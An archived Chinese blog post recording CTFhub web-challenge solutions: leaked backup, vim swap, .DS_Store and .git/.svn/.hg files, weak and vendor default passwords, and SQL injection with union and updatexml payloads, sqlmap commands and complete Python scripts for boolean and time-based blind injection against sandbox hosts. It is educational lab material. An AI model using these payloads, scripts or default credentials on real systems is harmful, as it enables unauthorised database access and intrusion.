---
title: CTFhub-learning-recording-web
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/04/15/ctfhub-learning-recording-web
published_at: '2026-04-15'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: CTFhub-learning-recording-web 信息泄露 备份文件下…
license: 版权归原作者所有
content_hash: sha256:75ebb427cf2b30241f4b7aee737aadb0e1f9c8dd7e55b0bd1c7e4dd9b304b772
---

> **原文标题**：CTFhub-learning-recording-web
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/04/15/ctfhub-learning-recording-web>
> **发布日期**：2026-04-15 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年4月15日2026年4月15日[CTF WriteUp](https://grrchmy.cn/category/ctf-writeup/)

# CTFhub-learning-recording-web

# 信息泄露

## 备份文件下载

### 网站源码

打开容器，用dirsearch扫描：

```bash
python dirsearch.py -u http://challenge-6deb64317ee0e69f.sandbox.ctfhub.com:10800/
```

扫描到:

```powershell
[21:59:50] 200 -    1KB - /www.zip
```

![image-20251119220313553](./images/02.webp)

然后去访问，下载了一个文件：

![image-20251119220628356](./images/03.webp)

vscode 打开没有赛秒有用的信息，flag….txt里也没有flag

最后解决办法就是访问:

```html
http://challenge-6deb64317ee0e69f.sandbox.ctfhub.com:10800/flag_1941728979.txt
```

所以flag就是；

```txtx
ctfhub{ed2b2f5b5b826115fdf50dfd}
```

### bak文件

![image-20251119220847423](./images/04.webp)

提示在 source code里,扫描一下：

没有结果

仔细看了题目是bak文件，所以访问：

```bash
http://challenge-6b43988ee9c13256.sandbox.ctfhub.com:10800/index.php/index.php.bak
```

浏览器直接下载了一个index.php.bak文件，查看:

![image-20251119221422438](./images/05.webp)

得到flag

### vim缓存

在使用vim时会创建临时缓存文件，关闭vim时缓存文件则会被删除，当vim异常退出后，因为未处理缓存文件，导致可以通过缓存文件恢复原始文件内容

在`nuI1`的那本里有下面的内容，当时没有注意看：

以 index.php 为例：第一次产生的交换文件名为 `.index.php.swp`
再次意外退出后，将会产生名为 `.index.php.swo` 的交换文件
第三次产生的交换文件则为 `.index.php.swn`

![image-20251119221531507](./images/06.webp)

尝试访问：

```bash
http://challenge-2aa782ebed4a0952.sandbox.ctfhub.com:10800/.index.php.swp
```

![image-20251119222007069](./images/07.webp)

得到文件：

用`vscode`提示是二进制文件，用`010Editor`打开，选择UTF-8编码即可得到：

![image-20251119222145269](./images/08.webp)

### .DS_Store

.DS_Store是Mac OS保存文件夹的自定义属性的隐藏文件，如文件的图标位置或背景色，相当于Windows的desktop.ini。 其删除以后的副作用就是这些信息的失去。

和别人交换文件（或你做的网页需要上传的时候）应该把 .DS_Store 文件删除比较妥当，因为里面包含了一些你不一定希望别人看见的信息。尤其是网站，通过 .DS_Store 可以知道这个目录里面所有文件的清单，很多时候这是一个不希望出现的问题。

**在`NewstarCTF2025`里面有这个题目**

访问：

```bash
http://challenge-0c5559103a078792.sandbox.ctfhub.com:10800/.DS_Store
```

![image-20251119222723268](./images/09.webp)

![image-20251119223210762](./images/10.webp)

```bash
┌──(kali㉿kali)-[~/Desktop/临时项目]
└─$ cat DS_Store
Bud1
 �

DSDB@�@ @ @$252f4dcac3d42c94abfb0c264e6e9b6b.txtnoteustr
flag here!
```

访问:

```txt
http://challenge-0c5559103a078792.sandbox.ctfhub.com:10800/252f4dcac3d42c94abfb0c264e6e9b6b.txt
```

![image-20251119223337454](./images/11.webp)

### phpinfo

![image-20251119224946986](./images/12.webp)

## Git泄露

**Log**

当前大量开发人员使用git进行版本控制，对站点自动部署。如果配置不当,可能会将.git文件夹直接部署到线上环境。这就引起了git泄露漏洞。请尝试使用BugScanTeam的GitHack完成本题

GitHack是一个.git泄露利用脚本，通过泄露的.git文件夹下的文件，重建还原工程源代码。

渗透测试人员、攻击者，可以进一步审计代码，挖掘：文件上传，SQL注射等web安全漏洞。

**Usage**

```
python GitHack.py http://www.openssl.org/.git/
```

第一次尝试无果：

![image-20251120105514824](./images/13.webp)

其实是输错了，没有加上.git

![image-20251120105749463](./images/14.webp)

转到kali里面要方便一点：

```bash
python2 GitHack.py http://challenge-aa79b94fb9c1e3a8.sandbox.ctfhub.com:10800/.git
```

![image-20251120111405557](./images/15.webp)

### Stash

还是使用GitHack

```bahs
python2 GitHack.py http://challenge-6c3826361e85bf92.sandbox.ctfhub.com:10800/.git
```

下载之后进入文件夹，输入`git stash list`,之后输入`git stash pop`查看最近的修改记录

![image-20251120112257845](./images/16.webp)

### Index

与之前一样

输入

```bash
python2 Githack.py http://challenge-a53bcef6a02eee55.sandbox.ctfhub.com:10800/.git
```

进入文件夹，`git show`即可得到答案

![image-20251120112807588](./images/17.webp)

### SVN泄露

安装dvcs-ripper

```bash
git clone https://github.com/kost/dvcs-ripper.git
```

安装依赖库：

```bash
sudo apt-get install perl libio-socket-ssl-perl libdbd-sqlite4-perl libclass-dbi-perl libio-all-lwp-perl
sudo apt-get install libparallel-forkmanager-perl libredis-perl libalgorithm-combinatorics-perl
sudo apt-get install cvs subversion git bzr mercurial
```

在dvcs-ripper文件夹下运行

```bash
perl rip-svn.pl -v -u http://challenge-c06ed0e0bd693f7d.sandbox.ctfhub.com:10800/.svn/
```

遇到了问题：

```bash
┌──(root㉿kali)-[/home/kali/Desktop/dvcs-ripper]
└─# perl rip-svn.pl -v -u http://challenge-c06ed0e0bd693f7d.sandbox.ctfhub.com:10800/.svn/
[i] Found new SVN client storage format!
install_driver(SQLite) failed: Can't locate DBD/SQLite.pm in @INC (you may need to install the DBD::SQLite module) (@INC entries checked: /etc/perl /usr/local/lib/x86_64-linux-gnu/perl/5.40.1 /usr/local/share/perl/5.40.1 /usr/lib/x86_64-linux-gnu/perl5/5.40 /usr/share/perl5 /usr/lib/x86_64-linux-gnu/perl-base /usr/lib/x86_64-linux-gnu/perl/5.40 /usr/share/perl/5.40 /usr/local/lib/site_perl) at (eval 70) line 3.
Perhaps the DBD::SQLite perl module hasn't been fully installed,
or perhaps the capitalisation of 'SQLite' isn't right.
Available drivers: DBM, ExampleP, File, Gofer, MariaDB, Mem, Proxy, Sponge.
 at rip-svn.pl line 85.
```

其实是缺少了SQLite 驱动模块

```bash
sudo apt update
sudo apt install libdbd-sqlite3-perl
```

在运行一次就OK：

```bash
perl rip-svn.pl -v -u http://challenge-2ab0e92051b916d8.sandbox.ctfhub.com:10800/.svn/
```

```bahs
perl rip-svn.pl -v -c -u http://challenge-2ab0e92051b916d8.sandbox.ctfhub.com:10800/.svn/
```

然后cd 进入`pristine`，进入2f，cat读取文件即可。

```bash
┌──(root㉿kali)-[/home/kali/Desktop/dvcs-ripper/.svn]
└─# cd pristine

┌──(root㉿kali)-[/home/…/Desktop/dvcs-ripper/.svn/pristine]
└─# la -la
总计 16
drwxrwxr-x 4 kali kali 4096 11月20日 14:28 .
drwxrwxr-x 5 kali kali 4096 11月20日 14:28 ..
drwxr-xr-x 2 root root 4096 11月20日 14:28 2f
drwxr-xr-x 2 root root 4096 11月20日 14:28 bf

┌──(root㉿kali)-[/home/…/Desktop/dvcs-ripper/.svn/pristine]
└─# cd 2f

┌──(root㉿kali)-[/home/…/dvcs-ripper/.svn/pristine/2f]
└─# ls -la
总计 12
drwxr-xr-x 2 root root 4096 11月20日 14:28 .
drwxrwxr-x 4 kali kali 4096 11月20日 14:28 ..
-rw-r--r-- 1 root root   33 11月20日 14:35 2fed51341b4690fe37c4ab690cb0c389fbd11dbc.svn-base

┌──(root㉿kali)-[/home/…/dvcs-ripper/.svn/pristine/2f]
└─# cat 2fed51341b4690fe37c4ab690cb0c389fbd11dbc.svn-base
ctfhub{2ae699354bbcfe03a18c28d1}
```

### HG泄露

当开发人员使用 Mercurial 进行版本控制，对站点自动部署。如果配置不当,可能会将.hg 文件夹直接部署到线上环境。这就引起了 hg 泄露漏洞。

还是使用新下载的工具`dvcs-ripper`:

但是选择的模式不一样，这次是hg，注意区别

```bash
perl ./rip-hg.pl -v -u http://challenge-2a73aef5f2bc9dcb.sandbox.ctfhub.com:10800/.hg
```

得到了一个.hg文件，打开，看到有一个txt文件：

```bash
┌──(root㉿kali)-[/home/kali/Desktop/dvcs-ripper]
└─# cd .hg

┌──(root㉿kali)-[/home/kali/Desktop/dvcs-ripper/.hg]
└─# ls -la
总计 44
drwxr-xr-x 4 root root 4096 11月20日 14:53 .
drwxrwxr-x 5 kali kali 4096 11月20日 14:45 ..
-rw-r--r-- 1 root root   57 11月20日 14:47 00changelog.i
-rw-r--r-- 1 root root  127 11月20日 14:47 dirstate
-rw-r--r-- 1 root root    8 11月20日 14:47 last-message.txt
-rw-r--r-- 1 root root   59 11月20日 14:47 requires
drwxr-xr-x 3 root root 4096 11月20日 14:45 store
-rw-r--r-- 1 root root    7 11月20日 14:47 undo.branch
-rw-r--r-- 1 root root    9 11月20日 14:47 undo.desc
-rw-r--r-- 1 root root  127 11月20日 14:47 undo.dirstate
drwxr-xr-x 2 root root 4096 11月20日 14:45 wcache

┌──(root㉿kali)-[/home/kali/Desktop/dvcs-ripper/.hg]
└─# cat last-message.txt
add flag
```

无果，接下来使用强大的grep直接搜索就好，当然也可以手动去打开文件一个一个去看。

```bash
┌──(root㉿kali)-[/home/kali/Desktop/dvcs-ripper/.hg]
└─# grep -r flag
last-message.txt:add flag
grep: store/undo: 匹配到二进制文件
grep: store/00changelog.i: 匹配到二进制文件
store/fncache:data/flag_170046698.txt.i
grep: store/00manifest.i: 匹配到二进制文件
grep: dirstate: 匹配到二进制文件
grep: undo.dirstate: 匹配到二进制文件
```

然后我们到网页去打开：

![image-20251120145902601](./images/18.webp)

## 密码口令

### 弱口令

弱口令爆破得到用户名为admin，密码是admin888

![image-20251120152233220](./images/19.webp)

### 默认口令

**默认口令通常是设备或系统在出厂时预设的密码，常见的有“admin”、“123456”、“password”等。**

百度搜索网关的默认口令：

亿邮的邮件网关系统，系统有三个默认的帐号（`admin:+-ccccc`、`eyougw:admin@(eyou)`、`eyouuser:eyou_admin`） 的账户信息，分别测试之后即可

![网关默认口令](./images/20.webp)

一个一个是试试：

除非是新生赛，这种题没必要出

账户：eyougw

密码：admin@(eyou）

![image-20251120153523416](./images/21.webp)

## SQL注入

### 注入流程：

1.判断数据类型

```bash
id=1 and 1=1    不报错         id=1 and 1=2        报错      #数字型
id=1' and 1=1#      不报错         id=1' and 1=2#      报错      #字符型
```

2.使用order by查询字段数
order by x 后面接数字x是根据该表的第x列以默认升序方式排列，如果没有第x列则会报错，反之会执行。可以不断使用order by x这种方式来判断该表的字段数。（在这里都是2个字段，即order by 3就报错）

3.使用联合查询爆库名

```bash
union select database();
```

4.使用联合查询爆表名

```bash
union select database(),group_concat(table_name) from information_schema.tables where table_schema=database();
```

5.使用联合查询爆字段名

```bash
union select database(),group_concat(column_name) from information_schema.columns where table_schema=database() and table_name="查询到的表名";\
```

6.使用联合查询在表中查询所需要的字段信息

```bash
union select database(),group_concat(username,'+',password) from "表名"
```

### 整数型注入

按照SQl注入的一般流程来，我们已经知道是整数型，现在来判断字段数：

```php
1 order by 2
```

网页回显信息，据徐判断，

```php
1 order by 3
```

网页没有回显信息

所以字段数就是2

接下来就是使用联合查询爆库名

```php
-1 union select 1,database()
```

对于这一段

*[图片缺失: IMG_20251120_160846.jpg]*

*[图片缺失: IMG_20251120_160629.jpg]*

网页回显：

```bash
select * from news where id=-1 union select 1,database()
ID: 1
Data: sqli
```

数据库名是`sqli`

查询数据库下的表名：

```bash
-1 union select database(),group_concat(table_name) from information_schema.tables where table_schema=database();
```

回显:

![](./images/22.webp)

有两个表名，我们选择flag 表

```bash
-1 union select database(),group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='flag'
```

回显:

![](./images/23.webp)

flag表中中只有一个字段也是flag

```bash
-1 union select 1,flag from sqli.flag
```

回显:

![](./images/24.webp)

### 字符型注入

![image-20251120162415949](./images/25.webp)

3-2表达式没有直接被计算成1，得出不是数字型注入，是字符型

将后面的’注释掉即可

```bahs
-1 union select 1,flag from sqli.flag'
```

![image-20251120163236589](./images/26.webp)

### 报错注入

前面已经知晓sqli

| 目的 | Payload（updatexml） |
| --- | --- |
| 查库名 | `1 and updatexml(1,concat(0x7e,database(),0x7e),1)` |
| 查所有表 | `1 and updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema=数据库名),0x7e),1)` |
| 查列名 | `1 and updatexml(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_name=表名),0x7e),1)` |
| 查数据 | `1 and updatexml(1,concat(0x7e,(select 列名 from 表 limit 0,1),0x7e),1)` |

即可得到flag

### 布尔注入

```bash
http://challenge-147865dd79ed7fc8.sandbox.ctfhub.com:10800/
sqlmap -u "http://xxx.com?id=1" -D sqli -T flag --dump

sqlmap -u "http://challenge-147865dd79ed7fc8.sandbox.ctfhub.com:10800/?id=1" -D sqli -T flag --dump
python sqlmap.py -u "http://challenge-147865dd79ed7fc8.sandbox.ctfhub.com:10800/?id=1" --batch --dbs
```

直接用脚本跑吧;

```python
import requests

# ---- 配置区 ----

URL = "http://challenge-0d9326d70271f00f.sandbox.ctfhub.com:10800/?id="

# True 和 False 页面特征
TRUE_KEYWORD = "query_success"
FALSE_KEYWORD = "query_error"

# 想读取的字段（这里默认是 flag 表的 flag 字段）
def make_payload(pos, ascii_val):
    return f"1 and ascii(substr((select flag from flag limit 0,1),{pos},1))={ascii_val}--+"

# ---- 自动化布尔盲注核心函数 ----

def is_true(payload):
    r = requests.get(URL + payload)
    return TRUE_KEYWORD in r.text

def get_length():
    print("[*] 正在探测 flag 长度...")
    for length in range(1, 100):
        payload = f"1 and length((select flag from flag limit 0,1))={length}--+"
        if is_true(payload):
            print(f"[+] flag 长度 = {length}")
            return length
    return None

def get_flag(length):
    print("[*] 正在逐字爆破 flag 内容...")
    flag = ""
    for pos in range(1, length + 1):
        for c in range(32, 126):  # 可见字符 ASCII 区间
            payload = make_payload(pos, c)
            if is_true(payload):
                flag += chr(c)
                print(f"[+] 当前 flag = {flag}")
                break
    return flag

# ---- 主程序 ----

if __name__ == "__main__":
    print("[*] 自动布尔盲注开始")
    length = get_length()
    if length:
        flag = get_flag(length)
        print("\n================================")
        print(f"[✔] 最终 flag = {flag}")
        print("================================")
    else:
        print("[!] 无法获取长度，请检查 TRUE_KEYWORD 是否匹配正确页面。")
```

![image-20251120190502377](./images/27.webp)

### 时间盲注

就是不回显任何信息，但是可以输入停止时间的注入，要配合布尔盲注一起，可以用slqmap当然也可以使用通用脚本

http://challenge-8483bbce222db56e.sandbox.ctfhub.com:10800/?id=1

```python
import requests
import time
import threading
from queue import Queue

# ===============================================
# 配置区
# ===============================================
URL = "http://challenge-8483bbce222db56e.sandbox.ctfhub.com:10800/?id="

SLEEP_TIME = 3       # 服务端 sleep 秒数
THRESHOLD = 2        # 延迟判断阈值（大于此秒视为 True）
THREADS = 5          # 线程数量，可改大提升速度

TARGET_SQL = "(select flag from flag limit 0,1)"

# ===============================================
# 核心判断：是否触发 sleep
# ===============================================
def is_true(payload):
    url = URL + payload
    start = time.time()
    try:
        requests.get(url, timeout=SLEEP_TIME + 1)
    except:
        pass
    end = time.time()
    return (end - start) > THRESHOLD

# ===============================================
# 多线程任务处理
# ===============================================
class Worker(threading.Thread):
    def __init__(self, queue, results):
        threading.Thread.__init__(self)
        self.queue = queue
        self.results = results
        self.daemon = True
        self.start()

    def run(self):
        while True:
            pos, c = self.queue.get()
            payload = f"1 and if(ascii(substr({TARGET_SQL},{pos},1))={c},sleep({SLEEP_TIME}),1)--+"

            if is_true(payload):
                self.results[pos] = chr(c)
            self.queue.task_done()

# ===============================================
# 获取 flag 长度（单线程）
# ===============================================
def get_length():
    print("[*] 正在探测 flag 长度...")
    for length in range(1, 80):
        payload = f"1 and if(length({TARGET_SQL})={length},sleep({SLEEP_TIME}),1)--+"
        if is_true(payload):
            print(f"[+] flag 长度 = {length}")
            return length
    return None

# ===============================================
# 多线程爆破 flag
# ===============================================
def get_flag(length):
    print("[*] 多线程爆破 flag 中...")
    results = {}
    q = Queue()

    # 启动工作线程
    for _ in range(THREADS):
        Worker(q, results)

    # 添加任务
    for pos in range(1, length + 1):
        for c in range(32, 126):
            q.put((pos, c))

    # 等待所有任务完成
    q.join()

    # 拼出 flag
    flag = "".join(results[i] for i in range(1, length + 1))
    return flag

# ===============================================
# 主程序
# ===============================================
if __name__ == "__main__":
    print("===== 多线程时间盲注启动 =====")

    length = get_length()
    if not length:
        print("[!] 无法获取长度")
        exit()

    flag = get_flag(length)

    print("\n===============================")
    print("       最终 FLAG =", flag)
    print("===============================")
```

![image-20251120192722738](./images/28.webp)

### MySQL结构

截图一看还是注入(由于CTFhub自动将我的slqmap当成攻击不论我加上什么参数都不行，理论上都能实现，这里参考别人的图片)

```bash
sqlmap -u http://challenge-24606ea459b64efe.sandbox.ctfhub.com:10800/?id=1 -D sqli --tables
—D是数据库名
--tables 爆出表单名参数
```

可以爆出表单名：

![](./images/29.webp)

```bash
sqlmap -u http://challenge-24606ea459b64efe.sandbox.ctfhub.com:10800/?id=1 -D sqli -T ksfzkgqndc --column
爆出表单当中的栏目
```

![](./images/30.webp)

### cokie注入

Yakit抓包，找到cookie部分，然后构造出sqlmap：

```bash
sqlmap -u "http://challenge-f81a438fb22406c8.sandbox.ctfhub.com:10800/" \
       --cookie="id=1*; hint=xxxxxx" \
       --batch --random-agent --level=5 --risk=3 --tamper=space2comment
```

得到:

```bash
---
Parameter: Cookie #1* ((custom) HEADER)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: id=1 AND 1218=1218; hint=xxxxxx

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: id=1 AND (SELECT 3139 FROM (SELECT(SLEEP(5)))aduL); hint=xxxxxx

    Type: UNION query
    Title: MySQL UNION query (NULL) - 3 columns
    Payload: id=-5331 UNION ALL SELECT CONCAT(0x7170627671,0x7a586f6f7758747062596e4f45574c74715249654947736871534f7278546c56725354484472546d,0x717a717a71),NULL#; hint=xxxxxx
---
```

说明可以进行布尔注入，时间注入，UNION注入

就UNION注入吧

现在查看数据库名：

```bash
sqlmap -u "http://challenge-f81a438fb22406c8.sandbox.ctfhub.com:10800/" \
       --cookie="id=1*; hint=xxxxxx" \
       --dbs --batch
```

得到:

```bash
available databases [4]:
[*] information_schema
[*] mysql
[*] performance_schema
[*] sqli
```

查看sqli数据库的表单:

```
sqlmap -u "http://challenge-f81a438fb22406c8.sandbox.ctfhub.com:10800/" \
       --cookie="id=1*; hint=xxxxxx" \
       -D sqli --tables --batch
```

[CTFhub-learning-recording-web](https://grrchmy.cn/2026/04/15/ctfhub-learning-recording-web/)
<https://grrchmy.cn/2026/04/15/ctfhub-learning-recording-web/>

作者
:   清屿

发布于
:   2026年4月15日

更新于
:   2026年4月15日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#CTFHub](https://grrchmy.cn/tag/ctfhub/)
[#Web](https://grrchmy.cn/tag/web/)
